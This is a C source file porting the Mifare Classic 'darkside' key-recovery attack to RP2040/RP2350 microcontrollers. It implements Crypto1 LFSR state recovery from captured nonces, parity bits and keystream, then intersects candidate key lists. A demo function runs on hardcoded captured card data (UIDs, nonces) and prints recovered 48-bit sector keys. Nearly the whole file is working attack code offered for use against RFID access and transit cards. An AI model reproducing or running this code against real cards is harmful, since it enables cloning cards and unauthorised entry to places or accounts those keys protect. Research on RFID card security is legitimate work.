/*
 * darkside.c - Mifare Classic darkside attack core.
 *
 * Ported from ChameleonUltra's darkside tool to RP2040/RP2350.
 *
 * The original implementation used crapto1.c's lfsr_common_prefix()
 * which allocates ~128 MB RAM for the candidate state list. That is
 * unavailable on a microcontroller. This port:
 *   1. Replaces the 128 MB state-list allocation with a small fixed-size
 *      output buffer (DARKSIDE_MAX_STATES * 8 bytes). Candidate states
 *      are produced one at a time by check_pfx_parity() and only the
 *      valid ones are stored.
 *   2. lfsr_prefix_ks() allocates a small (~4 KB) candidate list.
 *   3. nonce2key() converts recovered states directly into 48-bit keys
 *      and stores them in ctx->keys[] with duplicate suppression.
 *   4. The parity-zero intersection logic from darkside.c's main() is
 *      folded into darkside_recover() so a multi-probe darkside attack
 *      can run entirely on-device.
 */

#pragma GCC optimize("O3")
#pragma GCC optimize("-funroll-all-loops")

#include "X_darkside.h"
#include "X_crackdemo.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <inttypes.h>
#include "X_mf1_darkside.h"

extern uint16_t u16DarkSideTimerCounter;  //recorde darkside time

/* ------------------------------------------------------------------ */
/* Helpers shared with the original crapto1.c darkside path.          */
/* ------------------------------------------------------------------ */

/* Fast-forward LFSR offsets used by the common-prefix attack. */
static const uint32_t fastfwd[2][8] = {
    { 0, 0x4BC53, 0xECB1, 0x450E2, 0x25E29, 0x6E27A, 0x2B298, 0x60ECB},
    { 0, 0x1D962, 0x4BC53, 0x56531, 0xECB1, 0x135D3, 0x450E2, 0x58980}
};

static int compare_uint64(const void* a, const void* b) {
    if(*(uint64_t*)b == *(uint64_t*)a) return 0;
    if(*(uint64_t*)b < *(uint64_t*)a) return 1;
    return -1;
}

/* In-place intersection of two sorted, -1-terminated uint64_t lists.
 * Result is written into listA; number of common elements is returned. */
static uint32_t intersection(uint64_t* listA, uint64_t* listB) {
    if(listA == NULL || listB == NULL) return 0;

    uint64_t *p1, *p2, *p3;
    p1 = p3 = listA;
    p2 = listB;

    while(*p1 != UINT64_C(-1) && *p2 != UINT64_C(-1)) {
        if(compare_uint64(p1, p2) == 0) {
            *p3++ = *p1++;
            p2++;
        } else {
            while(compare_uint64(p1, p2) < 0) ++p1;
            while(compare_uint64(p1, p2) > 0) ++p2;
        }
    }
    *p3 = UINT64_C(-1);
    return p3 - listA;
}

/* ------------------------------------------------------------------ */
/* lfsr_prefix_ks - enumerate 21-bit partial states matching the      */
/* observed NACK keystream nibbles. Returns a -1-terminated array of  */
/* uint32_t (caller frees with free()). Returns NULL on alloc fail.   */
/* ------------------------------------------------------------------ */
#define PREFIX_CANDIDATES 1024

static uint32_t* lfsr_prefix_ks(uint8_t ks[8], int isodd) {
    uint32_t* candidates = malloc(PREFIX_CANDIDATES * sizeof(uint32_t));
    if(!candidates) return NULL;

    int size = 0;

    for(int i = 0; i < (1 << 21); ++i) {
        int good = 1;
        for(uint32_t c = 0; good && c < 8; ++c) {
            uint32_t entry = i ^ fastfwd[isodd][c];
            good &= (BIT(ks[c], isodd)     == filter(entry >> 1));
            good &= (BIT(ks[c], isodd + 2) == filter(entry));
        }
        if(good && size < PREFIX_CANDIDATES - 1) {
            candidates[size++] = i;
        }
    }

    candidates[size] = (uint32_t)-1;
    return candidates;
}

/* ------------------------------------------------------------------ */
/* check_pfx_parity_one - validate a single (odd, even) candidate     */
/* against the reader response and parity bits. On success the final  */
/* Crypto1 state (after all rollbacks) is written to *out.            */
/* ------------------------------------------------------------------ */
static bool check_pfx_parity_one(uint32_t prefix, uint32_t rresp,
                                 uint8_t parities[8][8],
                                 uint32_t odd, uint32_t even,
                                 struct Crypto1State* out, uint32_t no_par) {
    uint32_t good = 1;
    struct Crypto1State sl;

    for(uint32_t c = 0; good && c < 8; ++c) {
        sl.odd  = odd  ^ fastfwd[1][c];
        sl.even = even ^ fastfwd[0][c];

        napi_lfsr_rollback_bit(&sl, 0, 0);
        napi_lfsr_rollback_bit(&sl, 0, 0);

        uint32_t ks3 = napi_lfsr_rollback_bit(&sl, 0, 0);
        uint32_t ks2 = napi_lfsr_rollback_word(&sl, 0, 0);
        uint32_t ks1 = napi_lfsr_rollback_word(&sl, prefix | (c << 5), 1);

        if(no_par) break;

        uint32_t nr = ks1 ^ (prefix | (c << 5));
        uint32_t rr = ks2 ^ rresp;

        good &= evenparity32(nr & 0x000000ff) ^ parities[c][3] ^ BIT(ks2, 24);
        good &= evenparity32(rr & 0xff000000) ^ parities[c][4] ^ BIT(ks2, 16);
        good &= evenparity32(rr & 0x00ff0000) ^ parities[c][5] ^ BIT(ks2,  8);
        good &= evenparity32(rr & 0x0000ff00) ^ parities[c][6] ^ BIT(ks2,  0);
        good &= evenparity32(rr & 0x000000ff) ^ parities[c][7] ^ ks3;
    }

    if(good) *out = sl;
    return good != 0;
}

/* ------------------------------------------------------------------ */
/* lfsr_common_prefix - memory-optimized common-prefix attack.        */
/* Writes up to max_states candidate Crypto1 states into out_states.  */
/* Returns the number of states written.                              */
/* ------------------------------------------------------------------ */
static uint32_t lfsr_common_prefix(uint32_t pfx, uint32_t rr,
                                   uint8_t ks[8], uint8_t par[8][8],
                                   uint32_t no_par,
                                   struct Crypto1State* out_states,
                                   uint32_t max_states) {
    uint32_t *odd, *even, *o, *e, top;
    uint32_t count = 0;

    odd  = lfsr_prefix_ks(ks, 1);
    even = lfsr_prefix_ks(ks, 0);

    if(!odd || !even) {
        free(odd);
        free(even);
        return 0;
    }

    for(o = odd; *o + 1; ++o) {
        for(e = even; *e + 1; ++e) {
            for(top = 0; top < 64; ++top) {
                *o += 1u << 21;
                *e += (!(top & 7) + 1u) << 21;

                struct Crypto1State st;
                if(check_pfx_parity_one(pfx, rr, par, *o, *e, &st, no_par)) {
                    if(count < max_states) {
                        out_states[count++] = st;
                    }
                }
            }
        }
    }

    free(odd);
    free(even);
    return count;
}

/* ------------------------------------------------------------------ */
/* nonce2key - recover candidate secret keys from one darkside probe. */
/* Writes up to max_keys unique keys into keys[]. Returns the count.  */
/* ------------------------------------------------------------------ */
static uint32_t nonce2key(uint32_t uid, uint32_t nt, uint32_t nr,
                          uint32_t ar, uint64_t par_info, uint64_t ks_info,
                          uint64_t* keys, uint32_t max_keys) {
    uint8_t ks3x[8], par[8][8];
    uint32_t i, j;

    /* Reset the last five significant bits of the reader nonce. */
    nr &= 0xFFFFFF1F;

    for(i = 0; i < 8; i++) {
        ks3x[7 - i] = (uint8_t)((ks_info >> (i * 8)) & 0x0F);
        uint8_t bt = (uint8_t)((par_info >> (i * 8)) & 0xFF);

        par[7 - i][0] = (bt >> 0) & 1;
        par[7 - i][1] = (bt >> 1) & 1;
        par[7 - i][2] = (bt >> 2) & 1;
        par[7 - i][3] = (bt >> 3) & 1;
        par[7 - i][4] = (bt >> 4) & 1;
        par[7 - i][5] = (bt >> 5) & 1;
        par[7 - i][6] = (bt >> 6) & 1;
        par[7 - i][7] = (bt >> 7) & 1;
    }

    struct Crypto1State* states = malloc(DARKSIDE_MAX_STATES * sizeof(struct Crypto1State));
    if(!states) return 0;

    uint32_t state_count = lfsr_common_prefix(nr, ar, ks3x, par,
                                              (par_info == 0),
                                              states, DARKSIDE_MAX_STATES);

    uint32_t key_count = 0;
    for(i = 0; i < state_count; i++) {
        napi_lfsr_rollback_word(&states[i], uid ^ nt, 0);

        uint64_t key;
        crypto1_get_lfsr(&states[i], &key);

        /* Suppress duplicates. */
        bool dup = false;
        for(j = 0; j < key_count; j++) {
            if(keys[j] == key) { dup = true; break; }
        }
        if(!dup && key_count < max_keys) {
            keys[key_count++] = key;
        }
    }

    free(states);
    return key_count;
}

/* ------------------------------------------------------------------ */
/* darkside_recover - public entry point.                             */
/*                                                                     */
/* Mirrors the control flow of the original darkside.c main():        */
/*   - each parameter set yields a candidate key list via nonce2key   */
/*   - for parity-zero probes (par_list == 0) consecutive lists are   */
/*     intersected to narrow down the true key                        */
/*   - the final key list is written to ctx->keys[]                   */
/* ------------------------------------------------------------------ */
bool darkside_recover(DarksideCtx* ctx) {
    ctx->key_count = 0;

    if(ctx->num_params < 1) return false;

    /* Scratch buffer for nonce2key output (one probe at a time). */
    uint64_t* scratch = malloc((DARKSIDE_MAX_KEYS + 1) * sizeof(uint64_t));
    if(!scratch) return false;

    /* Rolling key lists for the parity-zero intersection. */
    uint64_t* last_keylist = NULL;
    uint64_t* keylist      = NULL;

    /* Track the latest non-parity-zero result separately. */
    bool found_nonzero = false;

    for(uint32_t i = 0; i < ctx->num_params; i++) {
        uint32_t nt       = ctx->params[i].nt;
        uint32_t nr       = ctx->params[i].nr;
        uint32_t ar       = ctx->params[i].ar;
        uint64_t par_list = ctx->params[i].par_list;
        uint64_t ks_list  = ctx->params[i].ks_list;

        uint32_t keycount = nonce2key(ctx->uid, nt, nr, ar, par_list, ks_list,
                                      scratch, DARKSIDE_MAX_KEYS);

        if(keycount == 0) continue;

        if(par_list == 0) {
            /* Parity-zero attack: sort and intersect with previous list. */
            uint64_t* tmp = realloc(keylist, (keycount + 1) * sizeof(uint64_t));
            if(!tmp) continue;
            keylist = tmp;
            memcpy(keylist, scratch, keycount * sizeof(uint64_t));
            keylist[keycount] = UINT64_C(-1);
            qsort(keylist, keycount, sizeof(uint64_t), compare_uint64);

            if(last_keylist != NULL) {
                uint32_t ic = intersection(last_keylist, keylist);
                if(ic == 0) {
                    /* No common keys: discard intersection, keep this list. */
                    free(last_keylist);
                    last_keylist = keylist;
                    keylist = NULL;
                }
                /* else: intersection result already in last_keylist. */
            } else {
                last_keylist = keylist;
                keylist = NULL;
            }
        } else {
            /* Full-parity probe: keys are directly usable. Keep the last
             * successful result (multiple full-parity probes are rare;
             * the original tool printed whichever was found). */
            uint32_t n = (keycount < DARKSIDE_MAX_KEYS) ? keycount : DARKSIDE_MAX_KEYS;
            memcpy(ctx->keys, scratch, n * sizeof(uint64_t));
            ctx->key_count = n;
            found_nonzero = true;
        }
    }

    free(scratch);

    /* If a parity-zero intersection produced a final list, copy it out. */
    if(last_keylist != NULL) {
        uint32_t n = 0;
        while(last_keylist[n] != UINT64_C(-1) && n < DARKSIDE_MAX_KEYS) {
            ctx->keys[n] = last_keylist[n];
            n++;
        }
        ctx->key_count = n;
        free(last_keylist);
    }

    free(keylist);

    return (ctx->key_count > 0) || found_nonzero;
}

/* ------------------------------------------------------------------ */
/* Test-only wrappers (not used by the RP2040 firmware; used by the   */
/* native equivalence test against the original crapto1.c).           */
/* Define DARKSIDE_TEST when compiling on the host to enable them.    */
/* ------------------------------------------------------------------ */
#ifdef DARKSIDE_TEST
uint32_t* lfsr_prefix_ks_ported_test(uint8_t ks[8], int isodd) {
    return lfsr_prefix_ks(ks, isodd);
}

uint32_t lfsr_common_prefix_ported_test(uint32_t pfx, uint32_t rr,
                                        uint8_t ks[8], uint8_t par[8][8],
                                        uint32_t no_par,
                                        struct Crypto1State* out,
                                        uint32_t max) {
    return lfsr_common_prefix(pfx, rr, ks, par, no_par, out, max);
}
#endif

/*
UID: B4 78 2A E9
targetBlk: 03
Nt: 23D0AEC8
par_list: 77 9F DF 77 0F D7 97 1F
ks_list: 0D 03 08 0D 0E 01 02 0B
mf_nr_ar: 00 00 00 E0 00 00 00 00

UID: 44 F0 28 E9
targetTyp: 60
targetBlk: 03
Nt: EACEFAF2
par_list: 62 D2 5A 2A 3A 1A 92 72
ks_list: 06 0A 0B 01 02 0E 02 05
mf_nr_ar: 00 00 00 E0 00 00 00 00

UID: 44 F0 28 E9
targetTyp: 60
targetBlk: 03
Nt: EFE506B7
par_list: B8 C0 00 38 E0 A8 38 B0
ks_list: 01 0D 06 08 0D 0E 00 09
mf_nr_ar: 00 00 00 E1 00 00 00 00
*/
typedef struct {
    uint32_t uid;
    uint32_t nt;        /* encrypted tag nonce (nt_enc)            */
    uint32_t nr;        /* reader challenge (nr_enc)               */
    uint32_t ar;        /* reader response (ar_enc)                */
    uint64_t par_list;  /* packed parity bytes (8 bytes, 1 each)   */
    uint64_t ks_list;   /* packed keystream nibbles (8 nibbles)    */
} DataDarksideParam;

const DataDarksideParam Demo_DataDarksideParam[3] = {
    {0xB4782AE9, 0x23D0AEC8, 0x000000E0, 0x00000000, 0x779FDF770FD7971F, 0x0D03080D0E01020B},
    {0x44F028E9, 0xEACEFAF2, 0x000000E0, 0x00000000, 0x62D25A2A3A1A9272, 0x060A0B01020E0205},
    {0x44F028E9, 0xEFE506B7, 0x000000E1, 0x00000000, 0xB8C00038E0A838B0, 0x010D06080D0E0009}
};

extern uint64_t bytes_to_num(uint8_t *src, uint32_t len);
extern DarksideCore_t test_dc;
DarksideCtx dctx;
bool darkside_crack()
{
    printf("darkside crack start..\n");

    //DarksideCtx dctx;
    bool ok = false;

    memset(&dctx, 0, sizeof(dctx));
    #ifdef MF1_CRACK_DEMO_DATA
        dctx.uid                = Demo_DataDarksideParam[0].uid;
        dctx.num_params         = 1;

        dctx.params[0].nt       = Demo_DataDarksideParam[0].nt;
        dctx.params[0].ks_list  = Demo_DataDarksideParam[0].ks_list;
        dctx.params[0].par_list = Demo_DataDarksideParam[0].par_list;
        dctx.params[0].nr       = Demo_DataDarksideParam[0].nr;
        dctx.params[0].ar       = Demo_DataDarksideParam[0].ar;
    #else
        dctx.uid                = bytes_to_num(test_dc.uid, 4);
        dctx.num_params         = 1;

        dctx.params[0].nt       = bytes_to_num(test_dc.nt, 4);
        dctx.params[0].ks_list  = bytes_to_num(test_dc.ks_list, 8);
        dctx.params[0].par_list = bytes_to_num(test_dc.par_list, 8);
        dctx.params[0].nr       = bytes_to_num(test_dc.nr, 4);
        dctx.params[0].ar       = bytes_to_num(test_dc.ar, 4);
    #endif
    printf("\nDataset: UID=%08" PRIX32 " Nt=%08" PRIX32 "\n",
            dctx.uid, dctx.params[0].nt);
    printf("par_list = %016" PRIX64 "\n", dctx.params[0].par_list);        
    printf("ks_list  = %016" PRIX64 "\n", dctx.params[0].ks_list);
    printf("\nr=%08" PRIX32 " ar=%08" PRIX32 "\n",
            dctx.params[0].nr, dctx.params[0].ar);

    ok = darkside_recover(&dctx);

    if (ok && dctx.key_count > 0) {
        printf("  FOUND %u key(s):\n", dctx.key_count);
        for(uint32_t k = 0; k < dctx.key_count; k++) {
            printf("Key %u... %012" PRIx64 "\r\n", k + 1, dctx.keys[k]);
        }
    } else {
        printf("  No keys found.\n");
    }

    printf("darkside crack end..\n");

    u16DarkSideTimerCounter |= 0x8000;
    
    return ok;   
}
/*
bool darkside_crack()
{
    printf("darkside crack start..\n");

    DarksideCtx ctx;
    bool ok = false;

    for(uint8_t i=0; i<3; i++)
    {
        memset(&ctx, 0, sizeof(ctx));

        ctx.uid                = Demo_DataDarksideParam[i].uid;
        ctx.num_params         = 1;

        ctx.params[0].nt       = Demo_DataDarksideParam[i].nt;
        ctx.params[0].ks_list  = Demo_DataDarksideParam[i].ks_list;
        ctx.params[0].par_list = Demo_DataDarksideParam[i].par_list;
        ctx.params[0].nr       = Demo_DataDarksideParam[i].nr;
        ctx.params[0].ar       = Demo_DataDarksideParam[i].ar;

        printf("\nDataset %d: UID=%08" PRIX32 " Nt=%08" PRIX32 "\n",
                   i + 1, ctx.uid, ctx.params[0].nt);
        printf("  ks_list  = %016" PRIX64 "\n", ctx.params[0].ks_list);
        printf("  par_list = %016" PRIX64 "\n", ctx.params[0].par_list);

        int64_t diff_us;
        absolute_time_t t0 = get_absolute_time();
        ok = darkside_recover(&ctx);
        absolute_time_t t1 = get_absolute_time();
        diff_us = absolute_time_diff_us(t0, t1);
        printf("darkside time stamp: %d %lld us\n", i, diff_us); 

        if (ok && ctx.key_count > 0) {
            printf("  FOUND %u key(s):\n", ctx.key_count);
            for(uint32_t k = 0; k < ctx.key_count; k++) {
                printf("Key %u... %012" PRIx64 "\r\n", k + 1, ctx.keys[k]);
            }
        } else {
            printf("  No keys found.\n");
        }
    }

    printf("darkside crack end..\n");

    return ok;   
}
*/